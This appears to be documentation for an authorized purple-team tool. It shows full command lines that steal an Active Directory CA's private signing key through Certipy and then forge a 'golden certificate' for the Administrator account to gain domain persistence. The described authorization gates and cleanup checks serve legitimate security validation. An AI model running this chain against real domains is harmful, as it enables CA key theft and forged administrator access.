# CA signing-key backup through `purplesploit validate`

This is an explicit operator action. Supply a CA server and its
`Machine\CAName` configuration from the target environment. The command
preflights and removes Certipy's temporary service and backup files, then
reports a secret-free proof. It does not export the recovered signing key.

```sh
purplesploit validate run CA-KEY-BACKUP \
  --domain example.test --dc-ip 198.51.100.10 \
  --user operator --password '<private>' \
  --target 198.51.100.20 \
  --param 'ca_config=CAHOST\Example-CA' \
  --output ./validation-run --yes --allow-destructive
```

To use the key in the same operator command, select a principal SID and
ticket-backed access target. The engine passes the private CA bundle directly
between the two modules. It does not require a `--ca-pfx-file` export.

```sh
purplesploit validate chain \
  --domain example.test --dc-ip 198.51.100.10 \
  --user operator --password '<private>' \
  --map CA-KEY-BACKUP=198.51.100.20 \
  --param 'CA-KEY-BACKUP.ca_config=CAHOST\Example-CA' \
  --map GOLDEN-CERT=198.51.100.10 \
  --param 'GOLDEN-CERT.forged_user=Administrator' \
  --param 'GOLDEN-CERT.user_sid=S-1-5-21-100-200-300-500' \
  --goal S_persistence --output ./validation-run \
  --yes --allow-destructive
```

`--allow-destructive` is required because Certipy runs a temporary service on
the CA and retrieves its private key. The CLI also requires the configured
authorization gate. The backup stops if the fixed Certipy remote artifacts
already exist or if cleanup cannot be verified. The output report and receipt
record only the public result and cleanup state.
